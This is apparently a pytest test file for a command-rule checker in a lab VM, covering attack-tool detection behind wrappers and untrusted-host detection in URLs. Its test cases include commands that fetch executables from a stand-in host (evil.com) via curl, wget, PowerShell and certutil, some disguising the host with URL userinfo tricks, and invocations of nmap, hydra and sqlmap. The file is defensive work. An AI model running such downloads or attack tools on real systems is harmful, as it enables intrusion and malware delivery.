"""Rules for commands in a lab VM with internet (odd/tasks/eris-vm-lab.md S7)."""
from __future__ import annotations

import pytest

from core.lab_sources import attack_tool, lab_command_rule, untrusted_hosts


@pytest.mark.parametrize("cmd", [
    "nmap -sV 1.2.3.4", "sudo nmap x", "bash -c 'nmap x'", 'sh -c "nmap x"', "cmd /c nmap x",
    "powershell -c nmap x", "timeout 5 nmap x", "sudo -u root nmap x", "xargs nmap < hosts",
    "nice -n 5 nmap x", "proxychains nmap x", "echo hi\nnmap x", '"C:\\Program Files (x86)\\Nmap\\nmap.exe" x',
    "/usr/bin/hydra -l a ssh://x", "python3 -c \"import os; os.system('sqlmap -u x')\"", "msfconsole -q",
])
def test_attack_tools_are_found_behind_wrappers(cmd):
    assert attack_tool(cmd) is not None


@pytest.mark.parametrize("cmd", [
    "apt install -y nmap", "sudo apt-get install -y hydra sqlmap", "pip install python-nmap",
    "winget install Insecure.Nmap", "which nmap", "dpkg -l nmap", "echo listo", "ls /usr/share/nmap",
])
def test_installing_or_looking_up_an_attack_tool_is_not_running_it(cmd):
    assert attack_tool(cmd) is None


@pytest.mark.parametrize("cmd, host", [
    ("curl -LO https://github.com:x@evil.com/a.exe", "evil.com"),
    ("curl https://python.org:443@evil.com/x", "evil.com"),
    ("curl -O evil.com/a.exe", "evil.com"),
    ("wget evil-downloads.net/setup.exe", "evil-downloads.net"),
    ("powershell iwr evil.com/x -OutFile x.exe", "evil.com"),
    ("certutil -urlcache -f http:\\\\evil.com\\x a.exe", "evil.com"),
    ("curl -o a.exe //evil.com/a.exe", "evil.com"),
])
def test_untrusted_hosts_are_found_in_tricky_urls(cmd, host):
    assert host in untrusted_hosts(cmd)


@pytest.mark.parametrize("cmd", [
    "curl -LO https://www.python.org/ftp/python/3.12.8/python-3.12.8-amd64.exe",
    "curl -O www.python.org/ftp/x.exe", "HTTPS://PYTHON.ORG./x", "git clone https://github.com/psf/requests",
    "curl -o out.txt --max-time 5 https://pypi.org/simple/", "pip install requests==2.32.3", "echo a.b",
])
def test_trusted_sources_pass(cmd):
    assert untrusted_hosts(cmd) == []


def test_rules_apply_only_with_internet():
    assert lab_command_rule("bash -c 'nmap x'", "internet")
    assert lab_command_rule("bash -c 'nmap x'", "isolated") is None
    assert lab_command_rule(None, "internet") is None
